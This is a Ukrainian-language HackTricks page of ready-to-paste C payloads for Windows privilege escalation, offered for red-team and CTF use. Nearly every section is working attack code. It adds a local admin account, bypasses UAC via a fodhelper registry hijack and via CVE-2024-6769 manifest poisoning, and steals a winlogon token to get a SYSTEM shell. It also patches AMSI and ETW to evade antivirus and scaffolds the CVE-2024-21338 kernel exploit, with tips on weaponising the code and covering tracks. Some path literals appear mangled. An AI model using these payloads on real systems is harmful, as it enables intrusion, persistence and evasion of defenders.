# <span class="translation-source-anchor" id="windows-c-payloads"></span>C-пейлоади для Windows

{{#include ../../banners/hacktricks-training.md}}

На цій сторінці зібрано **невеликі автономні фрагменти коду C** , корисні під час локального підвищення привілеїв у Windows або після експлуатації.  Кожен пейлоад **зручно копіювати й вставляти**, він потребує лише Windows API / середовища виконання C і компілюється за допомогою `i686-w64-mingw32-gcc` (x86) або `x86_64-w64-mingw32-gcc` (x64).

> ⚠️  Ці пейлоади передбачають, що процес уже має мінімальні привілеї, необхідні для виконання дії (наприклад, `SeDebugPrivilege`, `SeImpersonatePrivilege` або контекст середнього рівня цілісності для обходу UAC).  Вони призначені для **операцій red team або CTF** , де експлуатація вразливості дала змогу виконувати довільний нативний код.

---

## <span class="translation-source-anchor" id="add-local-administrator-user"></span>Додати користувача з правами локального адміністратора

```c
// i686-w64-mingw32-gcc -s -O2 -o addadmin.exe addadmin.c
#include <stdlib.h>
int main(void) {
    system("net user hacker Hacker123! /add");
    system("net localgroup administrators hacker /add");
    return 0;
}
```

---

## <span class="translation-source-anchor" id="uac-bypass--fodhelperexe-registry-hijack-medium--high-integrity"></span>Обхід UAC — перехоплення реєстру `fodhelper.exe` (середній → високий рівень цілісності)
Під час запуску довіреного бінарного файла **`fodhelper.exe`** він звертається до наведеного нижче розділу реєстру **без фільтрації дієслова `DelegateExecute`**.  Розмістивши нашу команду в цьому розділі, зловмисник може обійти UAC *без* запису файла на диск.<sup>[[1]](#references)</sup>

*Шлях реєстру, до якого звертається `fodhelper.exe`*
```
HKCU\Software\Classes\ms-settings\Shell\Open\command
```
Мінімальний PoC, що відкриває підвищену консоль `cmd.exe`:

```c
// x86_64-w64-mingw32-gcc -municode -s -O2 -o uac_fodhelper.exe uac_fodhelper.c
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <stdlib.h>
#include <stdio.h>
#include <string.h>

int main(void) {
    HKEY hKey;
    const char *payload = "C:\\Windows\\System32\\cmd.exe"; // change to arbitrary command

    // 1. Create the vulnerable registry key
    if (RegCreateKeyExA(HKEY_CURRENT_USER,
        "Software\\Classes\\ms-settings\\Shell\\Open\\command", 0, NULL, 0,
        KEY_WRITE, NULL, &hKey, NULL) == ERROR_SUCCESS) {

        // 2. Set default value => our payload
        RegSetValueExA(hKey, NULL, 0, REG_SZ,
            (const BYTE*)payload, (DWORD)strlen(payload) + 1);

        // 3. Empty "DelegateExecute" value = trigger (")
        RegSetValueExA(hKey, "DelegateExecute", 0, REG_SZ,
            (const BYTE*)"", 1);

        RegCloseKey(hKey);

        // 4. Launch auto-elevated binary
        system("fodhelper.exe");
    }
    return 0;
}
```
*Перевірено на Windows 10 22H2 і Windows 11 23H2 (оновлення за липень 2025 року). Обхід досі працює, оскільки Microsoft не виправила відсутність перевірки цілісності в шляху `DelegateExecute`.*

---

## <span class="translation-source-anchor" id="uac-bypass--activation-context-cache-poisoning-ctfmonexe-cve-2024-6769"></span>Обхід UAC — отруєння кешу контекстів активації (`ctfmon.exe`, CVE-2024-6769)
Перепризначення диска + отруєння кешу контекстів активації досі працюють на оновлених збірках Windows 10/11, оскільки `ctfmon.exe` працює як довірений процес інтерфейсу користувача з високим рівнем цілісності й охоче завантажує файли з диска `C:` , до якого викликач отримав доступ через імперсонацію і повторно використовує будь-які перенаправлення DLL, які кешував `CSRSS`. Зловживання відбувається так: перепризначте `C:` на сховище, контрольоване зловмисником, розмістіть троянізований `msctf.dll`, запустіть `ctfmon.exe`, щоб отримати високий рівень цілісності, а потім попросіть `CSRSS` закешувати маніфест, який перенаправляє DLL, що використовується бінарним файлом з автоматичним підвищенням привілеїв (наприклад, `fodhelper.exe`), щоб під час наступного запуску завантажився ваш пейлоад без запиту UAC.<sup>[[5]](#references)</sup>

Практичний робочий процес:
1. Підготуйте підроблену структуру каталогів `%SystemRoot%\System32` і скопіюйте туди легітимний бінарний файл, який плануєте перехопити (зазвичай `ctfmon.exe`).
2. Скористайтеся `DefineDosDevice(DDD_RAW_TARGET_PATH)`, щоб перепризначити `C:` у вашому процесі, залишивши `DDD_NO_BROADCAST_SYSTEM`, аби зміна залишалася локальною.
3. Розмістіть DLL і маніфест у підробленій структурі каталогів, викличте `CreateActCtx/ActivateActCtx`, щоб додати маніфест до кешу контекстів активації, а потім запустіть бінарний файл з автоматичним підвищенням привілеїв, щоб він завантажив перенаправлену DLL безпосередньо у ваш шеллкод.
4. Щоб стерти сліди зловмисника, видаліть запис кешу (`sxstrace ClearCache`) або перезавантажте систему після завершення.

<details>
<summary>C — помічник для підробленого диска й отруєння маніфесту (CVE-2024-6769)</summary>

```c
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <shlwapi.h>
#pragma comment(lib, "shlwapi.lib")

BOOL WriteWideFile(const wchar_t *path, const wchar_t *data) {
    HANDLE h = CreateFileW(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return FALSE;
    DWORD bytes = (DWORD)(wcslen(data) * sizeof(wchar_t));
    BOOL ok = WriteFile(h, data, bytes, &bytes, NULL);
    CloseHandle(h);
    return ok;
}

int wmain(void) {
    const wchar_t *stage = L"C:\\Users\\Public\\fakeC\\Windows\\System32";
    SHCreateDirectoryExW(NULL, stage, NULL);
    CopyFileW(L"C:\\Windows\\System32\\ctfmon.exe", L"C:\\Users\\Public\\fakeC\\Windows\\System32\\ctfmon.exe", FALSE);
    CopyFileW(L".\\msctf.dll", L"C:\\Users\\Public\\fakeC\\Windows\\System32\\msctf.dll", FALSE);

    DefineDosDeviceW(DDD_RAW_TARGET_PATH | DDD_NO_BROADCAST_SYSTEM,
                     L"C:", L"\\??\\C:\\Users\\Public\\fakeC");

    const wchar_t manifest[] =
        L"<?xml version='1.0' encoding='UTF-8' standalone='yes'?>"
        L"<assembly xmlns='urn:schemas-microsoft-com:asm.v1' manifestVersion='1.0'>"
        L" <dependency><dependentAssembly>"
        L"  <assemblyIdentity name='Microsoft.Windows.Common-Controls' version='6.0.0.0'"
        L"   processorArchitecture='amd64' publicKeyToken='6595b64144ccf1df' language='*' />"
        L"  <file name='advapi32.dll' loadFrom='C:\\Users\\Public\\fakeC\\Windows\\System32\\msctf.dll' />"
        L" </dependentAssembly></dependency></assembly>";
    WriteWideFile(L"C:\\Users\\Public\\fakeC\\payload.manifest", manifest);

    ACTCTXW act = { sizeof(act) };
    act.lpSource = L"C:\\Users\\Public\\fakeC\\payload.manifest";
    ULONG_PTR cookie = 0;
    HANDLE ctx = CreateActCtxW(&act);
    ActivateActCtx(ctx, &cookie);

    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = { 0 };
    CreateProcessW(L"C:\\Windows\\System32\\ctfmon.exe", NULL, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);

    WaitForSingleObject(pi.hProcess, 2000);
    DefineDosDeviceW(DDD_REMOVE_DEFINITION, L"C:", L"\\??\\C:\\Users\\Public\\fakeC");
    return 0;
}
```

</details>

Порада щодо очищення: після отримання SYSTEM виконайте `sxstrace Trace -logfile %TEMP%\sxstrace.etl`, а потім `sxstrace Parse` під час тестування — якщо в журналі видно назву вашого маніфесту, її побачать і захисники, тож змінюйте шляхи під час кожного запуску.

---

## <span class="translation-source-anchor" id="spawn-system-shell-via-token-duplication-sedebugprivilege--seimpersonateprivilege"></span>Запуск оболонки SYSTEM через дублювання токена (`SeDebugPrivilege` + `SeImpersonatePrivilege`)
Якщо поточний процес має **обидва** привілеї — `SeDebug` і `SeImpersonate` (що типово для багатьох облікових записів служб), можна викрасти токен у `winlogon.exe`, продублювати його й запустити процес із підвищеними правами:

```c
// x86_64-w64-mingw32-gcc -O2 -o system_shell.exe system_shell.c -ladvapi32 -luser32
#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>

DWORD FindPid(const wchar_t *name) {
    PROCESSENTRY32W pe = { .dwSize = sizeof(pe) };
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    if (!Process32FirstW(snap, &pe)) return 0;
    do {
        if (!_wcsicmp(pe.szExeFile, name)) {
            DWORD pid = pe.th32ProcessID;
            CloseHandle(snap);
            return pid;
        }
    } while (Process32NextW(snap, &pe));
    CloseHandle(snap);
    return 0;
}

int wmain(void) {
    DWORD pid = FindPid(L"winlogon.exe");
    if (!pid) return 1;

    HANDLE hProc   = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    HANDLE hToken  = NULL, dupToken = NULL;

    if (OpenProcessToken(hProc, TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY | TOKEN_QUERY, &hToken) &&
        DuplicateTokenEx(hToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &dupToken)) {

        STARTUPINFOW si = { .cb = sizeof(si) };
        PROCESS_INFORMATION pi = { 0 };
        if (CreateProcessWithTokenW(dupToken, LOGON_WITH_PROFILE,
                L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL, CREATE_NEW_CONSOLE,
                NULL, NULL, &si, &pi)) {
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
        }
    }
    if (hProc) CloseHandle(hProc);
    if (hToken) CloseHandle(hToken);
    if (dupToken) CloseHandle(dupToken);
    return 0;
}
```
Докладніше про те, як це працює, дивіться тут:

{{#ref}}
sedebug-+-seimpersonate-copy-token.md
{{#endref}}

---

## <span class="translation-source-anchor" id="in-memory-amsi--etw-patch-defence-evasion"></span>Патч AMSI та ETW у пам’яті (обхід захисту)
Більшість сучасних антивірусних систем і EDR-рішень покладаються на **AMSI** та **ETW** для виявлення шкідливої поведінки. Завчасне виправлення обох інтерфейсів у поточному процесі дає змогу не сканувати скриптові корисні навантаження (наприклад, PowerShell і JScript).<sup>[[2]](#references)</sup>

```c
// gcc -o patch_amsi.exe patch_amsi.c -lntdll
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <stdio.h>

void Patch(BYTE *address) {
    DWORD oldProt;
    // mov eax, 0x80070057 ; ret  (AMSI_RESULT_E_INVALIDARG)
    BYTE patch[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
    VirtualProtect(address, sizeof(patch), PAGE_EXECUTE_READWRITE, &oldProt);
    memcpy(address, patch, sizeof(patch));
    VirtualProtect(address, sizeof(patch), oldProt, &oldProt);
}

int main(void) {
    HMODULE amsi  = LoadLibraryA("amsi.dll");
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");

    if (amsi)  Patch((BYTE*)GetProcAddress(amsi,  "AmsiScanBuffer"));
    if (ntdll) Patch((BYTE*)GetProcAddress(ntdll, "EtwEventWrite"));

    MessageBoxA(NULL, "AMSI & ETW patched!", "OK", MB_OK);
    return 0;
}
```
*Наведений вище патч діє лише в поточному процесі; після його застосування новий процес PowerShell виконуватиметься без перевірки AMSI/ETW.*

---

## <span class="translation-source-anchor" id="create-child-as-protected-process-light-ppl"></span>Створення дочірнього процесу як Protected Process Light (PPL)
Під час створення дочірнього процесу запросіть для нього рівень захисту PPL за допомогою `STARTUPINFOEX` + `PROC_THREAD_ATTRIBUTE_PROTECTION_LEVEL`. Це задокументований API; виклик буде успішним, лише якщо цільовий образ підписаний для запитаного класу підписувача (Windows/WindowsLight/Antimalware/LSA/WinTcb).<sup>[[3]](#references)[[4]](#references)</sup>

```c
// x86_64-w64-mingw32-gcc -O2 -o spawn_ppl.exe spawn_ppl.c
#include <windows.h>

int wmain(void) {
    STARTUPINFOEXW si = {0};
    PROCESS_INFORMATION pi = {0};
    si.StartupInfo.cb = sizeof(si);

    SIZE_T attrSize = 0;
    InitializeProcThreadAttributeList(NULL, 1, 0, &attrSize);
    si.lpAttributeList = (PPROC_THREAD_ATTRIBUTE_LIST)HeapAlloc(GetProcessHeap(), 0, attrSize);
    InitializeProcThreadAttributeList(si.lpAttributeList, 1, 0, &attrSize);

    DWORD lvl = PROTECTION_LEVEL_ANTIMALWARE_LIGHT; // choose the desired level
    UpdateProcThreadAttribute(si.lpAttributeList, 0,
        PROC_THREAD_ATTRIBUTE_PROTECTION_LEVEL,
        &lvl, sizeof(lvl), NULL, NULL);

    if (!CreateProcessW(L"C\\\Windows\\\System32\\\notepad.exe", NULL, NULL, NULL, FALSE,
                        EXTENDED_STARTUPINFO_PRESENT, NULL, NULL, &si.StartupInfo, &pi)) {
        // likely ERROR_INVALID_IMAGE_HASH (577) if the image is not properly signed for that level
        return 1;
    }
    DeleteProcThreadAttributeList(si.lpAttributeList);
    HeapFree(GetProcessHeap(), 0, si.lpAttributeList);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return 0;
}
```

Найчастіше використовувані рівні:
- `PROTECTION_LEVEL_WINDOWS_LIGHT` (2)
- `PROTECTION_LEVEL_ANTIMALWARE_LIGHT` (3)
- `PROTECTION_LEVEL_LSA_LIGHT` (4)

Перевірте результат у Process Explorer/Process Hacker за стовпцем Protection.

---

## <span class="translation-source-anchor" id="local-service---kernel-via-appidsys-smart-hash-ioctl-0x22a018-cve-2024-21338"></span>Від Local Service до ядра через Smart-Hash у `appid.sys` (`IOCTL 0x22A018`, CVE-2024-21338)
`appid.sys` надає об’єкт пристрою (`\\.\\AppID`), IOCTL обслуговування smart-hash якого приймає вказівники на функції, надані користувачем, якщо викликач працює від імені `LOCAL SERVICE`; Lazarus використовує це для вимкнення PPL і завантаження довільних драйверів, тому командам red team варто підготувати готовий тригер для використання в лабораторії.<sup>[[6]](#references)</sup>

Примітки щодо роботи:
- Вам усе одно потрібен токен `LOCAL SERVICE`. Викрадіть його у `Schedule` або `WdiServiceHost` за допомогою `SeImpersonatePrivilege`, а потім імперсонізуйте користувача перед зверненням до пристрою, щоб пройти перевірки ACL.
- IOCTL `0x22A018` очікує структуру з двома вказівниками на зворотні виклики (довжина запиту + функція читання). Спрямуйте обидва на заглушки в режимі користувача, які створюють перезапис токена або відображають примітиви ring-0, але залиште буфери RWX, щоб KernelPatchGuard не спричинив збій посеред ланцюжка.
- Після успішного виконання припиніть імперсонізацію та закрийте дескриптор пристрою; тепер захисники шукають неочікувані дескриптори `Device\\AppID`, тож закрийте його одразу після отримання привілеїв.

<details>
<summary>C — каркас тригера для зловживання smart-hash у `appid.sys`</summary>

```c
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <stdio.h>

typedef struct _APPID_SMART_HASH {
    ULONGLONG UnknownCtx[4];
    PVOID QuerySize;   // called first
    PVOID ReadBuffer;  // called with size returned above
    BYTE  Reserved[0x40];
} APPID_SMART_HASH;

DWORD WINAPI KernelThunk(PVOID ctx) {
    // map SYSTEM shellcode, steal token, etc.
    return 0;
}

int wmain(void) {
    HANDLE hDev = CreateFileW(L"\\\\.\\AppID", GENERIC_WRITE, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (hDev == INVALID_HANDLE_VALUE) {
        printf("[-] CreateFileW failed: %lu\n", GetLastError());
        return 1;
    }

    APPID_SMART_HASH in = {0};
    in.QuerySize = KernelThunk;
    in.ReadBuffer = KernelThunk;

    DWORD bytes = 0;
    if (!DeviceIoControl(hDev, 0x22A018, &in, sizeof(in), NULL, 0, &bytes, NULL)) {
        printf("[-] DeviceIoControl failed: %lu\n", GetLastError());
    }
    CloseHandle(hDev);
    return 0;
}
```

</details>

Мінімальне доопрацювання для озброєної збірки: відобразіть секцію RWX за допомогою `VirtualAlloc`, скопіюйте туди заглушку для дублювання токена, задайте `KernelThunk = section`, і після повернення `DeviceIoControl` ви маєте отримати права SYSTEM навіть під PPL.

---

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Перший запис: вступ і безфайловий обхід UAC (fodhelper.exe / ms-settings DelegateExecute)](https://winscripting.blog/2017/05/12/first-entry-welcome-and-uac-bypass/)
- [2] [Обхід AMSI за допомогою патчингу пам’яті](https://rastamouse.me/memory-patching-amsi-bypass/)
- [3] [CreateProcessAsPPL — мінімальний засіб запуску процесу PPL](https://github.com/2x7EQ13/CreateProcessAsPPL)
- [4] [Функція UpdateProcThreadAttribute (програми Win32) — Microsoft Learn](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-updateprocthreadattribute)
- [5] [Новий ланцюжок експлойтів дає змогу обійти UAC у Windows](https://www.darkreading.com/vulnerabilities-threats/exploit-chain-windows-uac-bypass)
- [6] [Lazarus і руткіт FudModule: більше, ніж BYOVD, — від адміністратора до ядра за допомогою zero-day](https://www.gendigital.com/blog/insights/research/lazarus-and-the-fudmodule-rootkit-beyond-byovd-with-an-admin-to-kernel-zero-day)

{{#include ../../banners/hacktricks-training.md}}
